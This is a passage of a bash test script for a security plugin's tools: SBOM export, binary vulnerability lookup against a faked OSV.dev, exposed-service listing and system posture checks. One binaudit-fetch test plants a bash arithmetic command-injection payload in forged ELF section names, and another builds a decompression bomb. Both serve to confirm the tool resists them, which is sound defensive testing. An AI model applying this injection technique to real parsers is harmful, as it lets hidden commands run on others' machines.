t "sbom-export: the epoch colon is encoded in the purl" jq -e '[.components[] | select(.name == "bar")][0].purl == "pkg:alpm/arch/bar@1%3A2.0-1?arch=any"' "$envs/out.cdx.json"
t "sbom-export: foreign packages are marked" jq -e '[.components[] | select(.properties)] | length == 1 and .[0].name == "bar"' "$envs/out.cdx.json"
printf '%s' '{"ok":true,"advisories":[{"name":"AVG-1","packages":"foo=1.0-1","severity":"High","type":"x","fixed":"1.1-1","cves":["CVE-2026-1"]}],"unconfirmed":[{"name":"AVG-2","packages":"bar=1:2.0-1","severity":"Medium","type":"y","fixed":"","cves":[]}]}' >"$envs/arch.json"
XDG_RUNTIME_DIR="$envs/rt" SENTRY_TEST_PACMAN_DB="$envs/db" SENTRY_TEST_PACMAN="$envs/bin/pacman" SENTRY_TEST_ARCH_JSON="$envs/arch.json" ./sbom-export --out "$envs/v.cdx.json" >/dev/null 2>&1
t "sbom-export: confirmed advisories are listed against their package" jq -e '[.vulnerabilities[] | select(.id == "AVG-1")][0] | (.affects[0].ref | startswith("pkg:alpm/arch/foo@")) and .analysis == null' "$envs/v.cdx.json"
t "sbom-export: unconfirmed advisories are listed as in triage" jq -e '[.vulnerabilities[] | select(.id == "AVG-2")][0].analysis.state == "in_triage"' "$envs/v.cdx.json"
echo '{"ok":true,"advisories":[{"name":"AVG-3","packages":"foo=1.0-1;bar=1:2.0-1","severity":"High","fixed":"","cves":[]}]}' >"$envs/two.json"
XDG_RUNTIME_DIR="$envs/rt" SENTRY_TEST_PACMAN_DB="$envs/db" SENTRY_TEST_PACMAN="$envs/bin/pacman" SENTRY_TEST_ARCH_JSON="$envs/two.json" ./sbom-export --out "$envs/two.cdx.json" >/dev/null 2>&1
t "sbom-export: an advisory lists every package it affects" jq -e '[.vulnerabilities[0].affects[].ref | capture("arch/(?<n>[a-z]+)@").n] == ["foo","bar"]' "$envs/two.cdx.json"
jq -cn '{ok: true, advisories: [range(0; 2000) | {name: "AVG-\(.)", packages: "foo=1.0-1", severity: "High", type: ("x" * 60), fixed: "1.1-1", cves: ["CVE-2026-1"]}]}' >"$envs/many.json"
XDG_RUNTIME_DIR="$envs/rt" SENTRY_TEST_PACMAN_DB="$envs/db" SENTRY_TEST_PACMAN="$envs/bin/pacman" SENTRY_TEST_ARCH_JSON="$envs/many.json" ./sbom-export --out "$envs/many.cdx.json" >/dev/null 2>&1
t "sbom-export: more advisories than fit in one argument (128 KB) still export" jq -e '.vulnerabilities | length == 2000' "$envs/many.cdx.json"
t "sbom-export: the file is private to you" bash -c "[[ \$(stat -c %a '$envs/out.cdx.json') == 600 ]]"
t "sbom-export runs on this machine" bash -c "./sbom-export --out '$envs/real.cdx.json' | jq -e '.ok == true and .components > 0'"

echo
echo "== binaudit-fetch =="

envb=$(new_env); B="$envb/home/.local/bin"; mkdir -p "$B" "$envb/rt" "$envb/st" "$envb/osv" "$envb/parts"; chmod 700 "$envb/rt"
head -c 270000 /dev/zero >"$envb/parts/pad"
# A Go program: build information as the Go linker lays it out (magic, Go version, module list).
{ printf '\xff Go buildinf:\x08\x02'; head -c 16 /dev/zero; printf '\x08go1.22.0\x01'
  printf 'path\texample.com/gotool\nmod\texample.com/gotool\t(devel)\t\ndep\tgolang.org/x/net\tv0.20.0\th1:x=\ndep\tgithub.com/old/thing\tv1.0.0\th1:y=\n=>\tgithub.com/new/thing\tv1.2.0\th1:z=\n'
  printf 'dep\tgit.corp.example/team/secret\tv0.0.0-20260101000000-abcdef123456\th1:a=\ndep\tmylocal/helper\tv1.0.0\th1:b=\ndep\tgithub.com/acme/internal-lib\tv1.0.0\th1:c=\ndep\tgithub.com/acme2/public\tv1.0.0\th1:d=\n'; } >"$envb/parts/go"
# A Rust program with cargo-auditable's embedded (zlib-compressed) dependency list.
node -e 'process.stdout.write(require("zlib").deflateSync(JSON.stringify({packages:[
  {name:"rusttool",version:"0.1.0",source:"local"},{name:"chrono",version:"0.4.19",source:"crates.io"},
  {name:"smallvec",version:"1.6.0",source:"crates.io"}]})))' >"$envb/parts/dep"
# A Rust program with only panic-message paths.
printf 'xx/root/.cargo/registry/src/index.crates.io-6f17d22bba15001f/time-0.1.40/src/lib.rs\0' >"$envb/parts/panic"
objcopy --add-section .go.buildinfo="$envb/parts/go" --add-section .pad="$envb/parts/pad" /usr/bin/true "$B/gotool"
# Go 1.13-1.17: build information holds pointers, not text. Before 1.13: none at all.
{ printf '\xff Go buildinf:\x08\x00'; head -c 32 /dev/zero; } >"$envb/parts/oldgo"
objcopy --add-section .go.buildinfo="$envb/parts/oldgo" --add-section .pad="$envb/parts/pad" /usr/bin/true "$B/oldgo"
objcopy --add-section .gopclntab="$envb/parts/pad" /usr/bin/true "$B/ancientgo"
objcopy --add-section .dep-v0="$envb/parts/dep" --add-section .pad="$envb/parts/pad" /usr/bin/true "$B/rusttool"
objcopy --add-section .rodata.x="$envb/parts/panic" --add-section .pad="$envb/parts/pad" /usr/bin/true "$B/rustpanic"
{ echo '#!/bin/sh'; head -c 270000 /dev/zero | tr '\0' '#'; } >"$B/script"; ln -s /usr/bin/true "$B/link"
chmod +x "$B"/*
cat >"$envb/responder" <<EOF
#!/bin/bash
tee -a "$envb/body.log" | jq -c '{results: [.queries[] | (.package.ecosystem + " " + .package.name + " " + .version) as \$k |
  {vulns: ({"Go stdlib 1.22.0": ["GO-2024-0001"], "Go golang.org/x/net 0.20.0": ["GO-2024-0002", "GHSA-aaaa-bbbb-cccc"],
    "crates.io time 0.1.40": ["RUSTSEC-2020-0071"], "crates.io chrono 0.4.19": ["RUSTSEC-2026-0543"],
    "crates.io smallvec 1.6.0": ["GHSA-smal-lvec-0001"]}[\$k] // [] | map({id: .}))}]}'
EOF
chmod +x "$envb/responder"
O="$envb/osv"
echo '{"id":"GO-2024-0001","summary":"net/http flood","aliases":["CVE-2024-0001"],"affected":[{"package":{"ecosystem":"Go","name":"stdlib"},"ranges":[{"events":[{"introduced":"0"},{"fixed":"1.21.9"},{"introduced":"1.22.0-0"},{"fixed":"1.22.2"},{"introduced":"1.23.0-0"},{"fixed":"1.23.1"}]}]}]}' >"$O/GO-2024-0001.json"
echo '{"id":"CVE-2024-0001","severity":[{"type":"CVSS_V3","score":"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"}]}' >"$O/CVE-2024-0001.json"
echo '{"id":"GO-2024-0002","summary":"x/net bug","aliases":["CVE-2024-0002"],"affected":[{"package":{"ecosystem":"Go","name":"golang.org/x/net"},"ranges":[{"events":[{"introduced":"0"},{"fixed":"0.23.0"}]}]}]}' >"$O/GO-2024-0002.json"
echo '{"id":"GHSA-aaaa-bbbb-cccc","summary":"x/net bug","aliases":["CVE-2024-0002","GO-2024-0002"],"database_specific":{"severity":"CRITICAL"},"affected":[]}' >"$O/GHSA-aaaa-bbbb-cccc.json"
echo '{"id":"RUSTSEC-2020-0071","summary":"time segfault","aliases":["CVE-2020-26235"],"severity":[{"type":"CVSS_V3","score":"CVSS:3.1/AV:L/AC:H/PR:N/UI:N/S:U/C:N/I:N/A:H"}],"affected":[{"package":{"ecosystem":"crates.io","name":"time"},"ranges":[{"events":[{"introduced":"0"},{"fixed":"0.2.23"}]}]}]}' >"$O/RUSTSEC-2020-0071.json"
echo '{"id":"RUSTSEC-2026-0543","summary":"chrono is unmaintained","affected":[{"package":{"ecosystem":"crates.io","name":"chrono"},"database_specific":{"informational":"unmaintained"}}]}' >"$O/RUSTSEC-2026-0543.json"
echo '{"id":"GHSA-smal-lvec-0001","summary":"smallvec overflow","aliases":["CVE-2021-25900"],"database_specific":{"severity":"HIGH"},"affected":[{"package":{"ecosystem":"crates.io","name":"smallvec"},"ranges":[{"events":[{"introduced":"0"},{"fixed":"1.6.1"}]}]}]}' >"$O/GHSA-smal-lvec-0001.json"
mkdir -p "$envb/home/.config/go"; echo 'GOPRIVATE=git.corp.example' >"$envb/home/.config/go/env"
# gotool is built from a checkout, like most programs: these check the lookup
# itself, so they send modules of unconfirmed origin (tested on their own below).
export SENTRY_OSV_UNCONFIRMED=1
run_bin() { SENTRY_TEST_GO_ENV="$envb/home/.config/go/env" SENTRY_PRIVATE_PATTERNS="github.com/acme/*" XDG_RUNTIME_DIR="$envb/rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/st" SENTRY_TEST_BIN_DIRS="$B" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch --force 2>/dev/null; }
bj=$(run_bin)
prog() { jq -c --arg p "$1" '[.findings[] | select(.program == $p)][0]' <<<"$bj"; }
t "binaudit-fetch finds the three Go/Rust programs and skips the script and the link" jq -e '.ok == true and .programs == 3 and .count == 3' <<<"$bj"
t "binaudit-fetch: Go version and modules are read, versions sent without the v" bash -c "jq -e '[.queries[] | .package.name + \"@\" + .version] | index(\"stdlib@1.22.0\") != null and index(\"golang.org/x/net@0.20.0\") != null' '$envb/body.log'"
t "binaudit-fetch: a replaced module (=>) is checked as its replacement" bash -c "jq -e '[.queries[].package.name] | index(\"github.com/new/thing\") != null and index(\"github.com/old/thing\") == null' '$envb/body.log'"
t "binaudit-fetch: GOPRIVATE from ~/.config/go/env keeps a module from being sent" bash -c "! grep -q 'git.corp.example' '$envb/body.log'"
t "binaudit-fetch: a local module name (no dot) is never sent" bash -c "! grep -q 'mylocal/helper' '$envb/body.log'"
t "binaudit-fetch: the plugin's own private patterns keep a module from being sent" bash -c "! grep -q 'acme/internal-lib' '$envb/body.log' && grep -q 'acme2/public' '$envb/body.log'"
t "binaudit-fetch: skipped private modules are counted" jq -e '.skippedPrivate == 3' <<<"$bj"
t "binaudit-fetch: Go programs too old to read are listed, not silently dropped" \
  jq -e '(.unchecked | sort) == ["~/.local/bin/ancientgo", "~/.local/bin/oldgo"] and ([.findings[].program] | index("oldgo") | not)' <<<"$bj"
# A section name with spaces can pose as readelf's offset and size columns, and
# bash arithmetic would run a command hidden there. The file is never started.
mkdir -p "$envb/evil" "$envb/evil-rt"; chmod 700 "$envb/evil-rt"
evil_elf() { objcopy --add-section "$2=$envb/parts/pad" /usr/bin/true "$envb/evil/$1"; chmod +x "$envb/evil/$1"; }
evil_elf offset ".dep-v0 PROGBITS 0 0+PATH[\$(touch\${IFS}$envb/ran-offset)] 10"
evil_elf size ".go.buildinfo PROGBITS 0 10 0+PATH[\$(touch\${IFS}$envb/ran-size)]"
ej=$(XDG_RUNTIME_DIR="$envb/evil-rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/evil-st" SENTRY_TEST_BIN_DIRS="$envb/evil" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch --force 2>/dev/null)
t "binaudit-fetch: a command hidden in a section's offset is never run" test ! -e "$envb/ran-offset"
t "binaudit-fetch: a command hidden in a section's size is never run" test ! -e "$envb/ran-size"
t "binaudit-fetch: files with forged section names don't break the check" jq -e '.ok == true' <<<"$ej"
# A 200 KB library list that unpacks to 200 MB is cut off, not loaded whole, and
# more libraries than fit in one 128 KB argument are still checked.
mkdir -p "$envb/big"
{ printf '\x78\x9c'; head -c 200000000 /dev/zero | tr '\0' ' ' | gzip -9c | tail -c +11; } >"$envb/parts/bomb"
objcopy --add-section .dep-v0="$envb/parts/bomb" --add-section .pad="$envb/parts/pad" /usr/bin/true "$envb/big/bomb"
jq -cn '{packages: [range(0; 6000) | {name: "crate-number-\(.)", version: "1.0.0", source: "crates.io"}] + [{name: "time", version: "0.1.40", source: "crates.io"}]}' >"$envb/parts/many.json"
{ printf '\x78\x9c'; gzip -nc "$envb/parts/many.json" | tail -c +11; } >"$envb/parts/many"
objcopy --add-section .dep-v0="$envb/parts/many" --add-section .pad="$envb/parts/pad" /usr/bin/true "$envb/big/many"
chmod +x "$envb/big"/*; mkdir -p "$envb/big-rt"; chmod 700 "$envb/big-rt"
gj=$(ulimit -v 1500000; XDG_RUNTIME_DIR="$envb/big-rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/big-st" SENTRY_TEST_BIN_DIRS="$envb/big" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch --force 2>/dev/null)
t "binaudit-fetch: 6001 libraries are checked, and a packed bomb is dropped" jq -e '.ok == true and .programs == 1 and .libraries == 6001 and .findings[0].program == "many"' <<<"$gj"
t "binaudit-fetch: an unpacked library list is capped" bash -c "grep -qF 'SENTRY_BIN_HEAD\" -c \"\$MAX_SECTION\" | \"\$SENTRY_BIN_JQ' binaudit-fetch"
: >"$envb/body.log"
SENTRY_SKIP_PRIVATE=0 XDG_RUNTIME_DIR="$envb/rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/st" SENTRY_TEST_BIN_DIRS="$B" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch >/dev/null 2>&1
t "binaudit-fetch: turning the option off sends every module (and the cached result is not reused)" bash -c "grep -q 'git.corp.example' '$envb/body.log'"
env -u GOSUMDB bash -c "$(declare -f run_bin); run_bin" _ >/dev/null
: >"$envb/body.log"
GOSUMDB=off SENTRY_TEST_GO_ENV="$envb/home/.config/go/env" XDG_RUNTIME_DIR="$envb/rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/st" SENTRY_TEST_BIN_DIRS="$B" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch >/dev/null 2>&1
t "binaudit-fetch: GOSUMDB=off keeps every Go module back (and the cached result is not reused)" \
  bash -c "jq -e '([.queries[] | select(.package.ecosystem == \"Go\") | .package.name] | unique == [\"stdlib\"])' '$envb/body.log'"
# Private patterns are read the way Go reads them (path.Match): classes
# and a trailing "/" work, and a pattern Go can't read holds every module back.
bin_pats() { : >"$envb/body.log"; SENTRY_PRIVATE_PATTERNS="$1" XDG_RUNTIME_DIR="$envb/rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb/st" SENTRY_TEST_BIN_DIRS="$B" \
  SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch --force >/dev/null 2>&1; }
bin_pats 'github.com/acme[0-9]/*'
t "binaudit-fetch: a Go character class in a private pattern keeps the module from being sent" \
  bash -c "! grep -q 'acme2/public' '$envb/body.log' && grep -q 'golang.org/x/net' '$envb/body.log'"
bin_pats 'github.com/[^x]cme2/'
t "binaudit-fetch: a negated class and a trailing / in a private pattern work as in Go" \
  bash -c "! grep -q 'acme2/public' '$envb/body.log' && grep -q 'golang.org/x/net' '$envb/body.log'"
bin_pats 'github.com/acme['
t "binaudit-fetch: a private pattern Go can't read keeps every Go module back (stdlib and crates still checked)" \
  bash -c "jq -e '([.queries[] | select(.package.ecosystem == \"Go\") | .package.name] | unique == [\"stdlib\"]) and any(.queries[]; .package.ecosystem == \"crates.io\")' '$envb/body.log'"
t "binaudit-fetch: only library names and versions are sent, never file paths" bash -c "! grep -q '$envb' '$envb/body.log'"
t "binaudit-fetch: a GO advisory and its GHSA twin count once" jq -e '.vulnCount == 2 and (.ids | index("GHSA-aaaa-bbbb-cccc") == null)' <<<"$(prog gotool)"
t "binaudit-fetch: severity comes from the GHSA twin when Go gives none" jq -e '.severity == "CRITICAL"' <<<"$(prog gotool)"
t "binaudit-fetch: the fix is the lowest fixed version on the program's branch" jq -e '[.libraries[] | select(.name == "stdlib")][0].fixed == "1.22.2"' <<<"$(prog gotool)"
t "binaudit-fetch: the path is shown under ~" jq -e '.paths == ["~/.local/bin/gotool"] and .toolchain == "Go 1.22.0"' <<<"$(prog gotool)"
t "binaudit-fetch: cargo-auditable dependency lists are read" jq -e '.language == "Rust" and (.toolchain | test("full dependency")) and .libraries[0].name == "smallvec" and .severity == "HIGH"' <<<"$(prog rusttool)"
t "binaudit-fetch: unmaintained-crate notices are dropped" jq -e '.vulnCount == 1 and ([.libraries[].name] | index("chrono") == null)' <<<"$(prog rusttool)"
t "binaudit-fetch: crates are found in Rust panic paths" jq -e '.libraries[0].name == "time" and .libraries[0].version == "0.1.40"' <<<"$(prog rustpanic)"
t "binaudit-fetch: a CVSS 3 vector gives the severity (5.1 = MEDIUM)" jq -e '.severity == "MEDIUM"' <<<"$(prog rustpanic)"
t "binaudit-fetch: what each file contains is cached" bash -c "grep -q 'gotool.*\"lang\":\"Go\"' '$envb/st/cyber-sentry-binaries-v2.tsv' && grep -q 'script.*\"lang\":\"none\"' '$envb/st/cyber-sentry-binaries-v2.tsv'"
# govulncheck (faked): the x/net advisory's code is not in gotool, the stdlib one is.
gv() { # go_version found-ids...
  local v=$1; shift
  printf '#!/bin/sh\necho %s\n' "'{\"SBOM\":{\"go_version\":\"$v\",\"modules\":[{\"path\":\"golang.org/x/net\",\"version\":\"v0.20.0\"}]}}'" >"$envb/gvc"
  for id; do printf 'echo %s\n' "'{\"finding\":{\"osv\":\"$id\",\"trace\":[{\"module\":\"stdlib\",\"function\":\"F\"}]}}'" >>"$envb/gvc"; done
  chmod +x "$envb/gvc"; rm -f "$envb/rt/omarchy-cyber-sentry/govulncheck.json"
}
gv go1.22.0 GO-2024-0001
bjg=$(SENTRY_TEST_GOVULNCHECK="$envb/gvc" run_bin)
t "binaudit-fetch: govulncheck leaves out an advisory whose code is not built in (and its GHSA twin)" \
  jq -e '.notInProgram == 1 and ([.findings[] | select(.program == "gotool")][0] | .vulnCount == 1 and .ids == ["GO-2024-0001"])' <<<"$bjg"
t "binaudit-fetch: Rust programs are not touched by govulncheck" jq -e '[.findings[].program] | index("rusttool") != null' <<<"$bjg"
gv go1.22.0-X:nodwarf5
bjg=$(SENTRY_TEST_GOVULNCHECK="$envb/gvc" run_bin)
t "binaudit-fetch: an unreadable Go version keeps the standard library advisories" \
  jq -e '[.findings[] | select(.program == "gotool")][0] | .ids == ["GO-2024-0001"]' <<<"$bjg"
bjg=$(SENTRY_GOVULNCHECK=0 SENTRY_TEST_GOVULNCHECK="$envb/gvc" run_bin)
t "binaudit-fetch: govulncheck can be switched off" jq -e '.notInProgram == 0 and ([.findings[] | select(.program == "gotool")][0].vulnCount == 2)' <<<"$bjg"
printf '#!/bin/sh\nexit 3\n' >"$envb/gvc"; rm -f "$envb/rt/omarchy-cyber-sentry/govulncheck.json"
bjg=$(SENTRY_TEST_GOVULNCHECK="$envb/gvc" run_bin)
t "binaudit-fetch: a failed govulncheck run leaves out nothing" jq -e '.ok == true and .notInProgram == 0 and ([.findings[] | select(.program == "gotool")][0].vulnCount == 2)' <<<"$bjg"
envb2=$(new_env); mkdir -p "$envb2/rt"; chmod 700 "$envb2/rt"; printf '#!/bin/sh\nexit 1\n' >"$envb2/down"; chmod +x "$envb2/down"
bj2=$(XDG_RUNTIME_DIR="$envb2/rt" SENTRY_TEST_HOME="$envb/home" SENTRY_TEST_STATE_DIR="$envb2" SENTRY_TEST_BIN_DIRS="$B" SENTRY_TEST_OSV_RESPONDER="$envb2/down" ./binaudit-fetch 2>/dev/null)
t "binaudit-fetch: OSV.dev unreachable with nothing saved is an error" jq -e '.ok == false and (.error | test("unreachable"))' <<<"$bj2"
t "binaudit-fetch runs on this machine" bash -c "timeout 300 ./binaudit-fetch | jq -e '.ok == true'"

echo
# Go modules are sent only when a program installed with `go install
# module@version` contains them; the rest of a checkout build is held back.
unset SENTRY_OSV_UNCONFIRMED
envu=$(new_env); U="$envu/home/.local/bin"; mkdir -p "$U" "$envu/rt" "$envu/st"; chmod 700 "$envu/rt"
cp "$B/gotool" "$U/gotool"
{ printf '\xff Go buildinf:\x08\x02'; head -c 16 /dev/zero; printf '\x08go1.22.0\x01'
  printf 'path\tgolang.org/x/vuln/cmd/govulncheck\nmod\tgolang.org/x/vuln\tv1.1.0\th1:q=\ndep\tgolang.org/x/net\tv0.20.0\th1:x=\n'; } >"$envb/parts/goinst"
objcopy --add-section .go.buildinfo="$envb/parts/goinst" --add-section .pad="$envb/parts/pad" /usr/bin/true "$U/govulncheck"
run_binu() { : >"$envb/body.log"; env "$@" SENTRY_TEST_GO_ENV="$envb/home/.config/go/env" XDG_RUNTIME_DIR="$envu/rt" SENTRY_TEST_HOME="$envb/home" \
  SENTRY_TEST_STATE_DIR="$envu/st" SENTRY_TEST_BIN_DIRS="$U" SENTRY_TEST_OSV_RESPONDER="$envb/responder" SENTRY_TEST_OSV_DETAILS_DIR="$O" ./binaudit-fetch 2>/dev/null; }
bju=$(run_binu -u GOSUMDB)
t "binaudit-fetch: modules only in a program built from a checkout are not sent; ones a go-install program vouches for are" \
  bash -c "jq -e '[.queries[] | select(.package.ecosystem == \"Go\") | .package.name] | unique == [\"golang.org/x/net\", \"golang.org/x/vuln\", \"stdlib\"]' '$envb/body.log'"
t "binaudit-fetch: held-back modules of unconfirmed origin are counted" jq -e '.skippedUnconfirmed == 3 and .skippedPrivate == 2' <<<"$bju"
bju=$(run_binu -u GOSUMDB SENTRY_OSV_UNCONFIRMED=1)
t "binaudit-fetch: the unconfirmed setting sends them (and the cached result is not reused)" \
  bash -c "grep -q 'acme2/public' '$envb/body.log'"
t "binaudit-fetch: with the setting on nothing is held back as unconfirmed" jq -e '.skippedUnconfirmed == 0' <<<"$bju"

echo "== expose-fetch =="

enve=$(new_env); mkdir -p "$enve/bin" "$enve/net/lo" "$enve/net/wlan0" "$enve/net/docker0" "$enve/net/virbr0"
cat >"$enve/bin/ss" <<'EOF'
#!/bin/sh
cat <<'X'
tcp LISTEN 0 4096 0.0.0.0:22 0.0.0.0:* ino:1 sk:1 cgroup:/system.slice/sshd.service <->
tcp LISTEN 0 4096 127.0.0.1:631 0.0.0.0:* ino:2 sk:2 cgroup:/system.slice/cups.service <->
tcp LISTEN 0 4096 172.17.0.1:53 0.0.0.0:* ino:3 sk:3 cgroup:/system.slice/systemd-resolved.service <->
udp UNCONN 0 0 0.0.0.0%virbr0:67 0.0.0.0:* ino:4 sk:4 cgroup:/system.slice/libvirtd.service <->
udp UNCONN 0 0 224.0.0.251:5353 0.0.0.0:* ino:5 sk:5 cgroup:/user.slice/user-1000.slice/user@1000.service/app.slice/app-graphical.slice/app-Hyprland-chromium-663108d0.scope <->
udp UNCONN 0 0 224.0.0.251:5353 0.0.0.0:* ino:6 sk:6 cgroup:/user.slice/user-1000.slice/user@1000.service/app.slice/app-org.chromium.Chromium-116447.scope <->
tcp LISTEN 0 512 192.168.0.5:8000 0.0.0.0:* uid:1000 ino:7 sk:7 cgroup:/user.slice/user-1000.slice/user@1000.service/app.slice/app-graphical.slice/app-Hyprland-foot-e3c5aa58.scope <->
tcp LISTEN 0 512 [::]:9000 [::]:* ino:8 sk:8 v6only:1 <->
X
EOF
printf '#!/bin/sh\necho "2: wlan0    inet 192.168.0.5/24 brd 192.168.0.255"\necho "3: docker0    inet 172.17.0.1/16 brd 172.17.255.255"\n' >"$enve/bin/ip"
printf '#!/bin/sh\nfor a; do echo "${FW:-inactive}"; done\n' >"$enve/bin/systemctl"
printf '#!/bin/sh\n[ "$1" = --user ] && { echo "[]"; exit 0; }\necho %s\n' "'[{\"unit\":\"sshd.service\",\"exposure\":\"9.6\",\"predicate\":\"UNSAFE\"},{\"unit\":\"cups.service\",\"exposure\":\"9.6\",\"predicate\":\"UNSAFE\"}]'" >"$enve/bin/analyze"
chmod +x "$enve/bin"/*
run_ex() { SENTRY_TEST_SS="$enve/bin/ss" SENTRY_TEST_IP="$enve/bin/ip" SENTRY_TEST_SYSTEMCTL="$enve/bin/systemctl" \
  SENTRY_TEST_ANALYZE="$enve/bin/analyze" SENTRY_TEST_SYS_NET="$enve/net" ./expose-fetch; }
ej=$(run_ex)
svc() { jq -c --arg n "$1" '[.services[] | select(.name == $n)][0]' <<<"$ej"; }
t "expose-fetch: loopback, docker0 and virbr0 sockets are local-only, not listed" jq -e '.ok == true and .localOnly == 3 and ([.services[].name] | index("cups") == null)' <<<"$ej"
t "expose-fetch: a service on 0.0.0.0 reaches every network, with its sandbox score" jq -e '.reach == "all" and .exposure == 9.6 and .kind == "system" and .ports == ["22/tcp"]' <<<"$(svc sshd)"
t "expose-fetch: a desktop app on a LAN address is named from its scope" jq -e '.kind == "app" and .reach == "network" and .exposure == null' <<<"$(svc foot)"
t "expose-fetch: mDNS is discovery, and one app's two windows show once" jq -e '[.services[] | select(.name | ascii_downcase == "chromium")] | length == 1 and .[0].discovery == true' <<<"$ej"
t "expose-fetch: a socket with no owner is listed as kernel or unknown" jq -e '.kind == "kernel" and .reach == "all"' <<<"$(svc 'kernel or unknown')"
t "expose-fetch: the least sandboxed reachable service comes first" jq -e '.services[0].name == "sshd" or .services[0].exposure == null' <<<"$ej"
t "expose-fetch: no firewall is reported" jq -e '.firewall == false' <<<"$ej"
t "expose-fetch: a running firewall is reported" bash -c "FW=active; export FW; $(declare -f run_ex); run_ex | jq -e '.firewall == true'"
t "expose-fetch runs on this machine" bash -c "./expose-fetch | jq -e '.ok == true'"

echo
echo "== posture-fetch =="

envp=$(new_env)
P=$envp/root; H=$envp/home; B=$envp/bin
mkdir -p "$P/etc/pacman.d" "$P/etc/ufw" "$P/etc/ssh/sshd_config.d" "$P/etc/systemd/system" "$P/etc/profile.d" \
  "$P/sys/firmware/efi/efivars" "$P/sys/kernel/security" "$P/proc/sys/fs" "$P/proc/sys/kernel/yama" \
  "$H/.config/autostart" "$B" "$envp/state"
cat >"$P/etc/pacman.conf" <<'EOF'
[options]
SigLevel = Required DatabaseOptional
[core]
Include = /etc/pacman.d/mirrorlist
[shady]
SigLevel = Optional TrustAll
[evil]
SigLevel = Never
EOF
echo 'Server = https://example.invalid/$repo' >"$P/etc/pacman.d/mirrorlist"
echo 'ENABLED=no' >"$P/etc/ufw/ufw.conf"
printf 'Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication yes\nPermitRootLogin yes\nKbdInteractiveAuthentication no\n' >"$P/etc/ssh/sshd_config"
echo 'PasswordAuthentication no' >"$P/etc/ssh/sshd_config.d/10-keys.conf"
touch "$P/etc/systemd/system/rat-agent.service"
echo pkg >"$P/etc/profile.d/pkg.sh"; echo mine >"$P/etc/profile.d/mine.sh"
printf '\x06\x00\x00\x00\x00' >"$P/sys/firmware/efi/efivars/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c"
printf '\x06\x00\x00\x00\x01' >"$P/sys/firmware/efi/efivars/SetupMode-8be4df61-93ca-11d2-aa0d-00e098032b8c"
echo 'none [integrity] confidentiality' >"$P/sys/kernel/security/lockdown"
for k in fs/protected_hardlinks fs/protected_fifos fs/protected_regular kernel/yama/ptrace_scope kernel/kptr_restrict kernel/dmesg_restrict; do echo 1 >"$P/proc/sys/$k"; done
echo 0 >"$P/proc/sys/fs/protected_symlinks"
printf 'Filename\tType\tSize\tUsed\tPriority\n/dev/sda3 partition 100 0 -2\n/dev/zram0 partition 100 0 100\n' >"$P/proc/swaps"
echo a >"$H/.config/autostart/a.desktop"
cat >"$B/systemctl" <<'EOF'
#!/bin/bash
for a in "$@"; do case $a in is-active) ;; sshd.service|ufw.service) echo active ;; *) echo inactive ;; esac; done
EOF
cat >"$B/ss" <<'EOF'
#!/bin/bash
echo 'LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1,fd=3))'
echo 'LISTEN 0 5 127.0.0.1:631 0.0.0.0:*'
echo 'LISTEN 0 5 172.17.0.1:53 0.0.0.0:*'
echo 'LISTEN 0 5 [::1]:631 [::]:*'
EOF
cat >"$B/ip" <<'EOF'
#!/bin/bash
echo '5: docker0    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0'
EOF
cat >"$B/findmnt" <<'EOF'
#!/bin/bash
[[ ${*: -1} == / ]] && echo /dev/sda2
exit 0
EOF
cat >"$B/lsblk" <<'EOF'
#!/bin/bash
printf 'part\ndisk\n'
EOF
cat >"$B/pacman" <<'EOF'
#!/bin/bash
echo /etc/profile.d/pkg.sh
EOF
chmod +x "$B"/*
posture() {
  HOME="$H" SENTRY_TEST_ROOT="$P" SENTRY_TEST_STATE_DIR="$envp/state" SENTRY_TEST_PACMAN="$B/pacman" \
  SENTRY_TEST_SS="$B/ss" SENTRY_TEST_SYSTEMCTL="$B/systemctl" SENTRY_TEST_FINDMNT="$B/findmnt" \
  SENTRY_TEST_LSBLK="$B/lsblk" SENTRY_TEST_IP="$B/ip" ./posture-fetch "$@" 2>/dev/null
}
pj=$(posture)
st() { jq -r --arg id "$1" '.checks[] | select(.id == $id) | .status' <<<"$pj"; }
t "posture-fetch: a SigLevel=Never repo is bad" jq -e '.checks[] | select(.id=="siglevel") | .status == "bad" and (.detail | test("evil")) and (.detail | test("shady"))' <<<"$pj"
t "posture-fetch: ufw service running but disabled is a warning" jq -e '.checks[] | select(.id=="firewall") | .status == "warn" and (.detail | test("disabled"))' <<<"$pj"
t "posture-fetch: only the non-loopback, non-bridge port is reported" jq -e '.checks[] | select(.id=="ports") | .status == "warn" and .detail == "TCP listening to the network with no firewall: 22 sshd"' <<<"$pj"
t "posture-fetch: firmware in Setup Mode is a warning" jq -e '.checks[] | select(.id=="secureboot") | .status == "warn" and (.detail | test("Setup Mode"))' <<<"$pj"
t "posture-fetch: unencrypted root and swap are named, zram is ignored" jq -e '.checks[] | select(.id=="encryption") | .status == "warn" and (.detail | test("/ swap /dev/sda3")) and (.detail | test("zram") | not)' <<<"$pj"
